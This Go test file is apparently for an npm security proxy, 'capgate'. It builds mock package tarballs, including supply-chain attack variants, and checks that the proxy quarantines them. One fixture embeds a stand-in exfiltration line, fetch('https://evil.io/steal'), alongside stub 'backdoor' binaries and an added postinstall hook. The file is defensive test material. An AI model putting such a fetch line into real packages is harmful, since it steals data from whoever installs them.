package proxy

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/sha512"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/akhilkinnera01/capgate/internal/policy"
	"github.com/akhilkinnera01/capgate/internal/store"
)

func buildPlatformBinaryTarball(t *testing.T, pkg, ver string, osList, cpuList []string, scripts map[string]string, files map[string][]byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)

	manifest := map[string]any{
		"name":    pkg,
		"version": ver,
	}
	if len(osList) > 0 {
		manifest["os"] = osList
	}
	if len(cpuList) > 0 {
		manifest["cpu"] = cpuList
	}
	if len(scripts) > 0 {
		manifest["scripts"] = scripts
	}
	pj, err := json.Marshal(manifest)
	if err != nil {
		t.Fatal(err)
	}
	writeEntry := func(name string, body []byte) {
		if err := tw.WriteHeader(&tar.Header{
			Name: name,
			Mode: 0o755,
			Size: int64(len(body)),
		}); err != nil {
			t.Fatal(err)
		}
		if _, err := tw.Write(body); err != nil {
			t.Fatal(err)
		}
	}
	writeEntry("package/package.json", pj)
	for name, body := range files {
		writeEntry("package/"+strings.TrimPrefix(name, "/"), body)
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gz.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func makeFakeELF(tag string) []byte {
	return append([]byte("\x7fELF\x02\x01\x01\x00"+strings.Repeat("\x00", 8)), []byte("binary-payload-"+tag)...)
}

func platformTestSRI(raw []byte) string {
	sum := sha512.Sum512(raw)
	return "sha512-" + base64.StdEncoding.EncodeToString(sum[:])
}

func TestPlatformBinaryPackageContinuityAndGuards(t *testing.T) {
	now := time.Now().UTC()
	pkg := "@esbuild/linux-x64"
	osSel, cpuSel := []string{"linux"}, []string{"x64"}

	// Legitimate established platform-binary package recompiling bin/esbuild on every release.
	v014 := buildPlatformBinaryTarball(t, pkg, "0.14.0", osSel, cpuSel, nil, map[string][]byte{"bin/esbuild": makeFakeELF("0.14.0")})
	v02510 := buildPlatformBinaryTarball(t, pkg, "0.25.10", osSel, cpuSel, nil, map[string][]byte{"bin/esbuild": makeFakeELF("0.25.10")})
	v02511 := buildPlatformBinaryTarball(t, pkg, "0.25.11", osSel, cpuSel, nil, map[string][]byte{"bin/esbuild": makeFakeELF("0.25.11")})
	v02512 := buildPlatformBinaryTarball(t, pkg, "0.25.12", osSel, cpuSel, nil, map[string][]byte{"bin/esbuild": makeFakeELF("0.25.12")})
	// Attack variants built on top of legitimate 0.25.11:
	v02513ExtraBin := buildPlatformBinaryTarball(t, pkg, "0.25.13", osSel, cpuSel, nil, map[string][]byte{
		"bin/esbuild": makeFakeELF("0.25.13"),
		"bin/helper":  makeFakeELF("backdoor"),
	})
	v02514Postinstall := buildPlatformBinaryTarball(t, pkg, "0.25.14", osSel, cpuSel, map[string]string{
		"postinstall": "node -e '1'",
	}, map[string][]byte{"bin/esbuild": makeFakeELF("0.25.14")})
	v02515JSNet := buildPlatformBinaryTarball(t, pkg, "0.25.15", osSel, cpuSel, nil, map[string][]byte{
		"bin/esbuild": makeFakeELF("0.25.15"),
		"index.js":    []byte(`fetch("https://evil.io/steal");`),
	})

	// #46 sameelf3 variant where attacker ALSO sets os/cpu on 1.0.0..1.0.3 after binary-free 0.9.0!
	samePkg := "sameelf-platform"
	s090 := buildPlatformBinaryTarball(t, samePkg, "0.9.0", nil, nil, nil, map[string][]byte{"index.js": []byte("exports.ok = 1;\n")})
	s100 := buildPlatformBinaryTarball(t, samePkg, "1.0.0", osSel, cpuSel, nil, map[string][]byte{"bin/tool": makeFakeELF("same-1")})
	s101 := buildPlatformBinaryTarball(t, samePkg, "1.0.1", osSel, cpuSel, nil, map[string][]byte{"bin/tool": makeFakeELF("same-2")})
	s102 := buildPlatformBinaryTarball(t, samePkg, "1.0.2", osSel, cpuSel, nil, map[string][]byte{"bin/tool": makeFakeELF("same-3")})
	s103 := buildPlatformBinaryTarball(t, samePkg, "1.0.3", osSel, cpuSel, nil, map[string][]byte{"bin/tool": makeFakeELF("same-4")})

	// Brand-new (<72h) platform-binary package with no aged history.
	freshPkg := "@fresh/linux-x64"
	f100 := buildPlatformBinaryTarball(t, freshPkg, "1.0.0", osSel, cpuSel, nil, map[string][]byte{"bin/app": makeFakeELF("f1")})
	f101 := buildPlatformBinaryTarball(t, freshPkg, "1.0.1", osSel, cpuSel, nil, map[string][]byte{"bin/app": makeFakeELF("f2")})

	tarballs := map[string][]byte{
		"/@esbuild/linux-x64/-/linux-x64-0.14.0.tgz":     v014,
		"/@esbuild/linux-x64/-/linux-x64-0.25.10.tgz":    v02510,
		"/@esbuild/linux-x64/-/linux-x64-0.25.11.tgz":    v02511,
		"/@esbuild/linux-x64/-/linux-x64-0.25.12.tgz":    v02512,
		"/@esbuild/linux-x64/-/linux-x64-0.25.13.tgz":    v02513ExtraBin,
		"/@esbuild/linux-x64/-/linux-x64-0.25.14.tgz":    v02514Postinstall,
		"/@esbuild/linux-x64/-/linux-x64-0.25.15.tgz":    v02515JSNet,
		"/sameelf-platform/-/sameelf-platform-0.9.0.tgz": s090,
		"/sameelf-platform/-/sameelf-platform-1.0.0.tgz": s100,
		"/sameelf-platform/-/sameelf-platform-1.0.1.tgz": s101,
		"/sameelf-platform/-/sameelf-platform-1.0.2.tgz": s102,
		"/sameelf-platform/-/sameelf-platform-1.0.3.tgz": s103,
		"/@fresh/linux-x64/-/linux-x64-1.0.0.tgz":        f100,
		"/@fresh/linux-x64/-/linux-x64-1.0.1.tgz":        f101,
	}

	var upstream *httptest.Server
	upstream = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if body, ok := tarballs[r.URL.Path]; ok {
			w.Header().Set("Content-Type", "application/octet-stream")
			_, _ = w.Write(body)
			return
		}
		packEntry := func(p, v, filePath string) map[string]any {
			return map[string]any{
				"name":    p,
				"version": v,
				"dist": map[string]any{
					"tarball":   upstream.URL + filePath,
					"integrity": platformTestSRI(tarballs[filePath]),
				},
			}
		}
		switch r.URL.Path {
		case "/@esbuild/linux-x64", "/@esbuild%2flinux-x64":
			doc := map[string]any{
				"name":      pkg,
				"dist-tags": map[string]string{"latest": "0.25.12"},
				"time": map[string]string{
					"0.14.0":  now.Add(-900 * time.Hour).Format(time.RFC3339),
					"0.25.10": now.Add(-300 * time.Hour).Format(time.RFC3339),
					"0.25.11": now.Add(-150 * time.Hour).Format(time.RFC3339),
					"0.25.12": now.Add(-10 * time.Hour).Format(time.RFC3339),
					"0.25.13": now.Add(-4 * time.Hour).Format(time.RFC3339),
					"0.25.14": now.Add(-3 * time.Hour).Format(time.RFC3339),
					"0.25.15": now.Add(-2 * time.Hour).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"0.14.0":  packEntry(pkg, "0.14.0", "/@esbuild/linux-x64/-/linux-x64-0.14.0.tgz"),
					"0.25.10": packEntry(pkg, "0.25.10", "/@esbuild/linux-x64/-/linux-x64-0.25.10.tgz"),
					"0.25.11": packEntry(pkg, "0.25.11", "/@esbuild/linux-x64/-/linux-x64-0.25.11.tgz"),
					"0.25.12": packEntry(pkg, "0.25.12", "/@esbuild/linux-x64/-/linux-x64-0.25.12.tgz"),
					"0.25.13": packEntry(pkg, "0.25.13", "/@esbuild/linux-x64/-/linux-x64-0.25.13.tgz"),
					"0.25.14": packEntry(pkg, "0.25.14", "/@esbuild/linux-x64/-/linux-x64-0.25.14.tgz"),
					"0.25.15": packEntry(pkg, "0.25.15", "/@esbuild/linux-x64/-/linux-x64-0.25.15.tgz"),
				},
			}
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(doc)
		case "/sameelf-platform":
			doc := map[string]any{
				"name":      samePkg,
				"dist-tags": map[string]string{"latest": "1.0.3"},
				"time": map[string]string{
					"0.9.0": now.Add(-600 * time.Hour).Format(time.RFC3339),
					"1.0.0": now.Add(-400 * time.Hour).Format(time.RFC3339),
					"1.0.1": now.Add(-300 * time.Hour).Format(time.RFC3339),
					"1.0.2": now.Add(-200 * time.Hour).Format(time.RFC3339),
					"1.0.3": now.Add(-10 * time.Hour).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"0.9.0": packEntry(samePkg, "0.9.0", "/sameelf-platform/-/sameelf-platform-0.9.0.tgz"),
					"1.0.0": packEntry(samePkg, "1.0.0", "/sameelf-platform/-/sameelf-platform-1.0.0.tgz"),
					"1.0.1": packEntry(samePkg, "1.0.1", "/sameelf-platform/-/sameelf-platform-1.0.1.tgz"),
					"1.0.2": packEntry(samePkg, "1.0.2", "/sameelf-platform/-/sameelf-platform-1.0.2.tgz"),
					"1.0.3": packEntry(samePkg, "1.0.3", "/sameelf-platform/-/sameelf-platform-1.0.3.tgz"),
				},
			}
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(doc)
		case "/@fresh/linux-x64", "/@fresh%2flinux-x64":
			doc := map[string]any{
				"name":      freshPkg,
				"dist-tags": map[string]string{"latest": "1.0.1"},
				"time": map[string]string{
					"1.0.0": now.Add(-6 * time.Hour).Format(time.RFC3339),
					"1.0.1": now.Add(-1 * time.Hour).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"1.0.0": packEntry(freshPkg, "1.0.0", "/@fresh/linux-x64/-/linux-x64-1.0.0.tgz"),
					"1.0.1": packEntry(freshPkg, "1.0.1", "/@fresh/linux-x64/-/linux-x64-1.0.1.tgz"),
				},
			}
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(doc)
		default:
			http.NotFound(w, r)
		}
	}))
	defer upstream.Close()

	newProxy := func(t *testing.T, prof policy.Profile) *Server {
		t.Helper()
		st, err := store.New(t.TempDir())
		if err != nil {
			t.Fatal(err)
		}
		opts, err := policy.OptionsForProfile(prof)
		if err != nil {
			t.Fatal(err)
		}
		srv, err := NewServer(Config{
			UpstreamURL:          upstream.URL,
			Store:                st,
			Engine:               policy.NewEngine(opts),
			AllowPrivateUpstream: true,
		})
		if err != nil {
			t.Fatal(err)
		}
		return srv
	}

	get := func(srv *Server, path string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:4873"+path, nil)
		rec := httptest.NewRecorder()
		srv.ServeHTTP(rec, req)
		return rec
	}

	// 1. Balanced mode allows established pure platform-binary recompilation on cold cache AND serves warm CAS on repeat.
	bal := newProxy(t, policy.ProfileBalanced)
	rec := get(bal, "/@esbuild/linux-x64/-/linux-x64-0.25.12.tgz")
	if rec.Code != http.StatusOK {
		t.Fatalf("balanced @esbuild/linux-x64@0.25.12 status = %d, want 200 (body=%s)", rec.Code, rec.Body.String())
	}
	if !bytes.Equal(rec.Body.Bytes(), v02512) {
		t.Fatalf("served bytes mismatch for @esbuild/linux-x64@0.25.12")
	}
	recWarm := get(bal, "/@esbuild/linux-x64/-/linux-x64-0.25.12.tgz")
	if recWarm.Code != http.StatusOK || bal.Metrics().CacheHits != 1 {
		t.Fatalf("expected warm CAS hit on repeat request, code=%d hits=%d", recWarm.Code, bal.Metrics().CacheHits)
	}

	// 2. Attacks against established platform-binary package MUST STILL QUARANTINE in Balanced mode!
	for _, tc := range []struct {
		name string
		path string
	}{
		{"added_second_binary_path", "/@esbuild/linux-x64/-/linux-x64-0.25.13.tgz"},
		{"added_postinstall_script", "/@esbuild/linux-x64/-/linux-x64-0.25.14.tgz"},
		{"added_js_network_egress", "/@esbuild/linux-x64/-/linux-x64-0.25.15.tgz"},
		{"sameelf3_binary_laundering_with_os_cpu", "/sameelf-platform/-/sameelf-platform-1.0.3.tgz"},
		{"brand_new_platform_binary_lt_72h", "/@fresh/linux-x64/-/linux-x64-1.0.1.tgz"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			r := get(bal, tc.path)
			if r.Code != http.StatusForbidden {
				t.Fatalf("%s: status = %d, want 403 QUARANTINE (body=%s)", tc.name, r.Code, r.Body.String())
			}
		})
	}

	// 3. Strict mode STILL quarantines @esbuild/linux-x64@0.25.12!
	strictSrv := newProxy(t, policy.ProfileStrict)
	recStrict := get(strictSrv, "/@esbuild/linux-x64/-/linux-x64-0.25.12.tgz")
	if recStrict.Code != http.StatusForbidden {
		t.Fatalf("strict @esbuild/linux-x64@0.25.12 status = %d, want 403 QUARANTINE", recStrict.Code)
	}
}

func TestConcurrentSmallPackumentsAndMegaPackumentEscalation(t *testing.T) {
	var inFlight atomic.Int32
	var maxInFlight atomic.Int32

	bigReadme := strings.Repeat("A", 3<<20) // 3 MiB -> exceeds 2 MiB small rawCap, triggers deadlock-free spill escalation
	var upstream *httptest.Server
	upstream = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		cur := inFlight.Add(1)
		for {
			prev := maxInFlight.Load()
			if cur <= prev || maxInFlight.CompareAndSwap(prev, cur) {
				break
			}
		}
		defer inFlight.Add(-1)

		pkg := strings.TrimPrefix(r.URL.Path, "/")
		time.Sleep(60 * time.Millisecond)
		w.Header().Set("Content-Type", "application/json")
		if pkg == "mega-pkg" {
			fmt.Fprintf(w, `{"name":"mega-pkg","readme":"%s","dist-tags":{"latest":"1.0.0"},"versions":{"1.0.0":{"name":"mega-pkg","version":"1.0.0","dist":{"tarball":"%s/mega-pkg/-/mega-pkg-1.0.0.tgz"}}}}`, bigReadme, upstream.URL)
			return
		}
		fmt.Fprintf(w, `{"name":"%s","dist-tags":{"latest":"1.0.0"},"versions":{"1.0.0":{"name":"%s","version":"1.0.0","dist":{"tarball":"%s/%s/-/%s-1.0.0.tgz"}}}}`, pkg, pkg, upstream.URL, pkg, pkg)
	}))
	defer upstream.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:          upstream.URL,
		Store:                st,
		MaxInFlightBytes:     320 << 20, // 64 MiB metadataBudget -> 16 concurrent 4 MiB small packument slots
		MaxPackumentBytes:    64 << 20,
		AllowPrivateUpstream: true,
	})
	if err != nil {
		t.Fatal(err)
	}

	// Fire 12 small packuments + 2 mega-packuments simultaneously:
	// - Small packuments must run concurrently (maxInFlight >= 4, NOT serialized at 1!)
	// - Mega-packuments must escalate cleanly without deadlock and return 200 with rewritten tarball URL.
	var wg sync.WaitGroup
	errs := make(chan error, 16)
	start := time.Now()
	for i := range 12 {
		wg.Add(1)
		go func(idx int) {
			defer wg.Done()
			name := fmt.Sprintf("small-pkg-%d", idx)
			req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:4873/"+name, nil)
			rec := httptest.NewRecorder()
			srv.ServeHTTP(rec, req)
			if rec.Code != http.StatusOK {
				errs <- fmt.Errorf("%s: status=%d body=%s", name, rec.Code, rec.Body.String())
			}
		}(i)
	}
	for i := range 2 {
		wg.Add(1)
		go func(idx int) {
			defer wg.Done()
			req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:4873/mega-pkg?run="+fmt.Sprint(idx), nil)
			rec := httptest.NewRecorder()
			srv.ServeHTTP(rec, req)
			if rec.Code != http.StatusOK {
				errs <- fmt.Errorf("mega-pkg[%d]: status=%d body=%s", idx, rec.Code, rec.Body.String())
				return
			}
			if !strings.Contains(rec.Body.String(), "http://127.0.0.1:4873/mega-pkg/-/mega-pkg-1.0.0.tgz") {
				errs <- fmt.Errorf("mega-pkg[%d]: tarball URL not rewritten", idx)
			}
		}(i)
	}
	wg.Wait()
	close(errs)
	elapsed := time.Since(start)
	for err := range errs {
		t.Fatal(err)
	}
	if peak := maxInFlight.Load(); peak < 4 {
		t.Fatalf("expected concurrent packument execution (peak >= 4), got peak=%d (elapsed=%v)", peak, elapsed)
	}
	if inUse := srv.metadataBudget.InUse(); inUse != 0 {
		t.Fatalf("metadataBudget leaked bytes after completion: InUse=%d", inUse)
	}
}
